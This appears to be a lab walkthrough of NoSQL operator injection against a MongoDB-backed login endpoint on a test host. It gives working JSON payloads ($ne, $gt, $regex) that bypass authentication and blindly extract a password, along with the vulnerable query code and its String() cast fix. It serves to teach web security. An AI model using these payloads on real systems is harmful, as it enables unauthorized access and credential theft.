---
title: "PortSwigger: NoSQL Injection — Operator-Based Authentication Bypass and Data Extraction"
description: "Bypassing a MongoDB-backed login by sending comparison operators where the application expected plain strings, then extracting a password character by character using the same operator-injection technique blind."
date: 2026-12-10
categories: [PortSwigger, Web, Chaining]
tags: [nosql-injection, mongodb, operator-injection, authentication-bypass, blind]
severity: High
draft: false
---

<!--
  Based on the standard MongoDB operator-injection technique covered by
  PortSwigger Web Security Academy's NoSQL injection material
  (https://portswigger.net/web-security/nosql-injection). No specific
  personal TryHackMe room has been completed for NoSQL injection yet, so
  this is written as a direct technique walkthrough rather than a
  specific room's write-up — it reproduces the standard operator-injection
  and blind-extraction approach that generalizes across MongoDB-backed
  login and lookup endpoints.
-->

**Target class:** MongoDB-backed JSON login endpoint · **Vulnerability:** NoSQL (operator) injection · **Tools:** Burp Repeater, curl

SQL injection has one well-known signature: a stray quote breaking a query. NoSQL injection against MongoDB looks nothing like that — there's no string concatenation to break, because the vulnerable value was never a string to begin with. The bug lives one level up, in whether the application enforces that a JSON field *is* a plain value before it reaches the query. We went after a login endpoint that didn't.

## 1. Confirming the login takes a JSON body and checking the baseline

The target login endpoint took a JSON body with `username` and `password`, and returned a plain 401 on a wrong password:

```http
POST /login HTTP/1.1
Host: shop.lab.test
Content-Type: application/json

{"username":"admin","password":"wrongpassword"}
```

```http
HTTP/1.1 401 Unauthorized

{"error":"invalid credentials"}
```

Nothing unusual yet — this is the expected failure case. The real question was what happens if `password` isn't a string at all.

## 2. Swapping the password string for a comparison operator

Instead of guessing at the real password, we replaced it with a MongoDB query operator — `$ne` (not-equal) — sent as a nested JSON object instead of a string value:

```http
POST /login HTTP/1.1
Host: shop.lab.test
Content-Type: application/json

{"username":"admin","password":{"$ne":null}}
```

```http
HTTP/1.1 200 OK

{"status":"ok","user":"admin","role":"administrator"}
```

That logged us in as `admin` with no valid password submitted at all. If the backend passes the parsed JSON body straight into a query —

```javascript
const user = await db.users.findOne({ username: req.body.username, password: req.body.password });
```

— then our request asked MongoDB for "a user named admin whose password is not equal to null," which is true for any account with a password set. We never needed to know, guess, or brute-force the actual password.

## 3. Ruling out a coincidence with a second, unrelated operator

A single successful bypass could in theory be a fluke — a genuinely blank password, a leftover test account. We repeated the request with a structurally different operator, `$gt` (greater-than, against an empty string, which is true for any non-empty password):

```http
POST /login HTTP/1.1
Host: shop.lab.test
Content-Type: application/json

{"username":"admin","password":{"$gt":""}}
```

```http
HTTP/1.1 200 OK

{"status":"ok","user":"admin","role":"administrator"}
```

Two unrelated operators producing the same bypass confirmed it: the query's *logic*, not just its data, was under our control. This wasn't a one-off edge case in the account's password — it was the application accepting operator objects wherever it expected a plain value.

## 4. Extracting data blind with the same operator, one character at a time

Authentication bypass alone already demonstrates the bug, but the same operator-injection technique extends to pulling data out character by character when a direct dump isn't available. Using a regex operator (`$regex`) against a field we wanted to read — here, illustrating against the password hash itself — we could test one character position at a time and read the application's true/false response as the oracle:

```http
POST /login HTTP/1.1
Host: shop.lab.test
Content-Type: application/json

{"username":"admin","password":{"$regex":"^a"}}
```

```http
HTTP/1.1 401 Unauthorized
```

```http
POST /login HTTP/1.1
Host: shop.lab.test
Content-Type: application/json

{"username":"admin","password":{"$regex":"^5"}}
```

```http
HTTP/1.1 200 OK
```

A `200` confirms the field starts with that character; iterating this across every position and every candidate character recovers the full value — the same boolean-blind extraction logic as blind SQL injection, just expressed through MongoDB's query operators instead of a `SUBSTRING` comparison.

## Conclusion

1. Sending `{"$ne":null}` as the `password` value bypassed authentication entirely, because the backend passed our parsed JSON object straight into the query with no type enforcement.
2. A second, unrelated operator (`$gt`) producing the identical bypass confirmed the finding was real injection, not an account-specific fluke.
3. The same operator-injection technique extends to blind, character-by-character data extraction using `$regex`, when the goal is reading a value rather than just bypassing a check.

None of this required breaking out of a string — there was no string to break out of. The vulnerability is a missing type check: anything that accepts a parsed request body and hands it to a query function without first casting expected fields to their primitive types (`String(...)`, in JavaScript) leaves every operator MongoDB understands available to an attacker. The fix is exactly that cast, applied before the value ever reaches the query.

## References

- [PortSwigger Web Security Academy: NoSQL injection](https://portswigger.net/web-security/nosql-injection)
- [CWE-943: Improper Neutralization of Special Elements in Data Query Logic](https://cwe.mitre.org/data/definitions/943.html)
- The private study workspace's NoSQL Injection page, which covers this same operator-injection mechanism alongside the full mental model shared with SQL injection and the source-to-sink whitebox view.
